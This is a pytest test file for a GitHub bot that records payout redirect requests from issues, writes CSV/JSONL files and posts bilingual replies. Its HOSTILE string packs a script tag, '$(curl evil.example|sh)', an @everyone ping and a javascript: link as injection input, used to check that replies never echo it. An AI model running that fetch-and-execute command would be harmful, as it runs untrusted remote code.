"""The robot around the core: order of issues, replies, the two files, git. GitHub and the chain are faked."""
import json
import shutil
import subprocess
from datetime import datetime, timezone
from pathlib import Path

import pytest

import helpers as H
import process_issues as P
import verify_request as V
import verify_requests as F

HEADER = ",".join(F.CSV_COLUMNS) + "\n"
STATUS_HEADER = ",".join(F.STATUS_COLUMNS) + "\n"
CREATED_ISO = datetime.fromtimestamp(H.CREATED, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
HOSTILE = "<script>alert(1)</script> $(curl evil.example|sh) @everyone [x](javascript:1)"


class FakeGitHub:
    def __init__(self):
        self.comments, self.closed, self.all_labels, self.broken = {}, {}, {}, set()

    def comment(self, number, text):
        if number in self.broken:
            raise OSError("GitHub did not answer")
        self.comments.setdefault(number, []).append(text)

    def label(self, number, label): self.all_labels.setdefault(number, []).append(label)
    def labels(self, number): return list(self.all_labels.get(number, []))

    def close(self, number, labels, completed):
        for label in labels:
            self.label(number, label)
        self.closed[number] = completed


def issue(number, body, labels=("redirect-request",), title="Redirect request: x", **extra):
    return {"number": number, "title": title, "body": body, "state": "open", "created_at": CREATED_ISO,
            "labels": [{"name": n} for n in labels], **extra}


def body_of(req) -> str:
    return f"Address 1: `{req['address_1']}`\nSigned text: `...`\n\n```json\n{json.dumps(req, indent=2)}\n```\n"


@pytest.fixture
def repo(tmp_path):
    (tmp_path / "redirects").mkdir()
    (tmp_path / "redirects/requests.csv").write_text(HEADER)
    (tmp_path / "redirects/requests.jsonl").write_text("")
    (tmp_path / "redirects/status.csv").write_text(STATUS_HEADER)
    return tmp_path


def files(repo):
    return tuple((repo / "redirects" / name).read_text() for name in ("requests.csv", "requests.jsonl", "status.csv"))


def run(w, repo, issues, chains=None, gh=None):
    gh, published = gh or FakeGitHub(), []
    finished = P.process(issues, gh, w.chains if chains is None else chains, w.data, repo, published.append)
    return gh, published, finished


def test_accepted_request_is_written_published_then_answered_and_closed(w, repo):
    gh, published, finished = run(w, repo, [issue(5, body_of(w.request()))])
    assert finished and [r["request_no"] for r in published] == [1]
    csv_text, jsonl, status = files(repo)
    assert status == STATUS_HEADER + f"{w.a1},redirect,{w.a2},1\n"
    row = json.loads(jsonl)
    assert set(row) == set(F.JSONL_KEYS) and row["issue_number"] == 5 and row["issue_created_at_utc"] == CREATED_ISO
    assert csv_text.splitlines()[0] == HEADER.strip() and csv_text.splitlines()[1].startswith(f"1,{row['accepted_at_utc']},{w.a1},{w.a2},")
    assert gh.closed == {5: True} and gh.all_labels[5] == ["redirect-accepted"]
    assert "row 1" in gh.comments[5][0] and "строка 1" in gh.comments[5][0] and w.a2 in gh.comments[5][0]
    assert "unless another valid request" in gh.comments[5][0] and "если не появится другая годная заявка" in gh.comments[5][0]
    assert len(gh.comments) == 1                               # nobody else is told anything
    assert [why for _, why in F.verify_file(repo, w.data)] == ["ok"]


@pytest.mark.parametrize("body", [
    None, "", "no json here", HOSTILE, "```json\n" + HOSTILE + "\n```", "```json\n{}\n```",
    "```json\n{}\n```\n```json\n{}\n```", "x" * 100000,
])
def test_malformed_issue_changes_no_file_and_is_never_echoed(w, repo, body):
    before = files(repo)
    gh, published, finished = run(w, repo, [issue(9, body, title=P.TITLE_PREFIX + HOSTILE)])
    assert finished and published == [] and files(repo) == before
    assert gh.closed == {9: False} and gh.all_labels[9] == ["redirect-rejected"]
    assert "evil.example" not in gh.comments[9][0] and "<script" not in gh.comments[9][0] and "@everyone" not in gh.comments[9][0]


def test_rejected_request_changes_no_file(w, repo):
    before = files(repo)
    gh, published, _ = run(w, repo, [issue(3, body_of(w.request(priv1=w.k_other))), issue(4, body_of(w.request(priv2=w.k_other)))])
    assert published == [] and files(repo) == before
    assert gh.closed == {3: False, 4: False}
    assert "signature_1_other_key" in gh.comments[3][0] and "signature_2_other_key" in gh.comments[4][0]


def test_two_different_requests_are_both_recorded_and_both_issues_are_told(w, repo):
    other = w.add_address_2("another address 2")
    first, second = issue(10, body_of(w.request()) + HOSTILE), issue(11, body_of(w.request(a2=other)) + HOSTILE)
    issues = P.requests_to_process([second, first], event={"issue": second})         # the list arrives in any order
    gh, published, finished = run(w, repo, issues)
    assert finished and [i["number"] for i in issues] == [10, 11]
    assert [r["address_2"] for r in published] == [w.a2, other]                       # both are recorded
    assert files(repo)[2] == STATUS_HEADER + f"{w.a1},not_issued,,1 2\n"
    assert gh.all_labels == {10: ["redirect-accepted", P.NOT_ISSUED_LABEL], 11: ["redirect-accepted", P.NOT_ISSUED_LABEL]}
    reply_2, notice_1 = gh.comments[11][0], gh.comments[10][1]
    for text in (reply_2, notice_1):
        assert "there are now two different requests for this address 1, so its payout is not issued and stays listed" in text.replace("There", "there")
        assert "выплата не выпускается и остаётся в списке" in text
        assert "evil.example" not in text and "<script" not in text and "@everyone" not in text
    assert "row 2" in notice_1 and other not in notice_1 and len(gh.comments[10]) == 2 and len(gh.comments[11]) == 1
    assert [why for _, why in F.verify_file(repo, w.data)] == ["ok", "ok"]
    gh2, published, _ = run(w, repo, [], gh=gh)                                         # a later run repeats nothing
    assert published == [] and len(gh.comments[10]) == 2 and len(gh.comments[11]) == 1


def test_three_requests_a2_other_a2_stay_not_issued(w, repo):
    other = w.add_address_2("another address 2")
    gh, published, _ = run(w, repo, [issue(1, body_of(w.request())), issue(2, body_of(w.request(a2=other))), issue(3, body_of(w.request()))])
    assert len(published) == 2 and files(repo)[2] == STATUS_HEADER + f"{w.a1},not_issued,,1 2\n"
    assert gh.all_labels[3] == ["redirect-duplicate"] and "row 1" in gh.comments[3][0]
    assert "payout is not issued" in gh.comments[3][0]                                 # the repeat is told how things stand


def test_notice_lost_to_a_failed_call_is_sent_by_the_next_run(w, repo):
    other = w.add_address_2("another address 2")
    gh = FakeGitHub()
    run(w, repo, [issue(1, body_of(w.request()))], gh=gh)
    gh.broken = {1}                                                                    # the earlier issue cannot be reached now
    with pytest.raises(OSError):
        run(w, repo, [issue(2, body_of(w.request(a2=other)))], gh=gh)
    assert len(gh.comments[1]) == 1 and files(repo)[2].endswith("not_issued,,1 2\n")  # recorded and public already
    gh.broken = set()
    run(w, repo, [], gh=gh)
    assert len(gh.comments[1]) == 2 and "row 2" in gh.comments[1][1] and P.NOT_ISSUED_LABEL in gh.all_labels[1]


def test_identical_repeat_is_closed_without_touching_the_files(w, repo):
    run(w, repo, [issue(1, body_of(w.request()))])
    before = files(repo)
    gh, published, _ = run(w, repo, [issue(2, body_of(w.request()))])
    assert published == [] and files(repo) == before and gh.all_labels[2] == ["redirect-duplicate"] and gh.closed == {2: True}
    assert "unless another valid request" in gh.comments[2][0]


def test_undecided_request_stops_the_queue_and_stays_open(w, repo):
    down = [w.chain(), H.FakeChain(down=True)]
    first, second = issue(1, body_of(w.request())), issue(2, body_of(w.request()))
    gh, published, finished = run(w, repo, [first, second], chains=down)
    assert not finished and published == [] and gh.closed == {} and 2 not in gh.comments      # nobody overtakes
    assert gh.all_labels == {1: ["redirect-retry"]} and len(gh.comments[1]) == 1
    again = issue(1, body_of(w.request()), labels=("redirect-request", "redirect-retry"))
    gh2, _, _ = run(w, repo, [again, second], chains=down)
    assert gh2.comments == {} and gh2.all_labels == {}                                           # no repeated comment
    gh3, published, finished = run(w, repo, [again, second])                                 # nodes are back
    assert finished and len(published) == 1 and gh3.all_labels == {1: ["redirect-accepted"], 2: ["redirect-duplicate"]}


def test_publish_failure_leaves_the_issue_open_for_the_next_run(w, repo):
    def fail(_row):
        raise subprocess.CalledProcessError(1, "git push")
    gh = FakeGitHub()
    with pytest.raises(subprocess.CalledProcessError):
        P.process([issue(1, body_of(w.request()))], gh, w.chains, w.data, repo, fail)
    assert gh.comments == {} and gh.closed == {}                 # never says "accepted" before the file is public


def test_which_issues_are_requests():
    listed = [issue(4, "b"), issue(2, "a", labels=()), issue(3, "c", labels=(), title="Question"),
              issue(6, "pr", pull_request={}), {**issue(7, "closed"), "state": "closed"}, "junk", None, {"number": "8"}]
    event = {"action": "opened", "issue": issue(9, "not listed yet")}
    assert [i["number"] for i in P.requests_to_process(listed, event)] == [2, 4, 9]
    assert [i["number"] for i in P.requests_to_process(listed, {})] == [2, 4]
    assert len(P.requests_to_process([issue(n, "x") for n in range(1, 200)], {})) == P.MAX_ISSUES_PER_RUN


def git(cwd, *args):
    subprocess.run(["git", "-c", "user.name=test", "-c", "user.email=test@example.invalid", *args], cwd=cwd, check=True,
                   capture_output=True)


@pytest.mark.skipif(shutil.which("git") is None, reason="git is not installed")
def test_publish_commits_and_survives_a_push_by_someone_else(w, tmp_path):
    """Real git, local folders only: a bare "remote", the robot's clone and a second clone that pushes first."""
    remote, robot, human = tmp_path / "remote.git", tmp_path / "robot", tmp_path / "human"
    git(tmp_path, "init", "-q", "--bare", "-b", "main", str(remote))
    git(tmp_path, "clone", "-q", str(remote), str(robot))
    (robot / "redirects").mkdir()
    (robot / "redirects/requests.csv").write_text(HEADER)
    (robot / "redirects/requests.jsonl").write_text("")
    (robot / "redirects/status.csv").write_text(STATUS_HEADER)
    (robot / "README.md").write_text("x\n")
    git(robot, "add", "."), git(robot, "commit", "-q", "-m", "init"), git(robot, "push", "-q", "-u", "origin", "main")
    for name, value in (("user.name", "github-actions[bot]"), ("user.email", "41898282+github-actions[bot]@users.noreply.github.com")):
        git(robot, "config", name, value)
    git(tmp_path, "clone", "-q", str(remote), str(human))
    (human / "README.md").write_text("changed by a person meanwhile\n")
    git(human, "commit", "-q", "-am", "docs"), git(human, "push", "-q")

    gh = FakeGitHub()
    assert P.process([issue(1, body_of(w.request()))], gh, w.chains, w.data, robot, lambda row: P.publish(row, robot))
    git(human, "pull", "-q")
    assert (human / "redirects/requests.jsonl").read_text() == (robot / "redirects/requests.jsonl").read_text() != ""
    assert (human / "redirects/status.csv").read_text() == STATUS_HEADER + f"{w.a1},redirect,{w.a2},1\n"
    log = subprocess.run(["git", "log", "--format=%an|%s", "-1"], cwd=human, capture_output=True, text=True).stdout.strip()
    assert log == "github-actions[bot]|redirects: accept request 1 (issue #1)"
    assert gh.closed == {1: True}


def test_reply_never_contains_requester_text():
    for code in V.MESSAGES:
        for state in ("", "redirect", "not_issued"):
            r = V.Result("rejected", code, row=1, params={"hours": 24}, state=state)
            assert "{" not in P.reply(r).replace("`{", "")       # every placeholder is filled
    assert "{" not in P.notice(3) and "row 3" in P.notice(3)
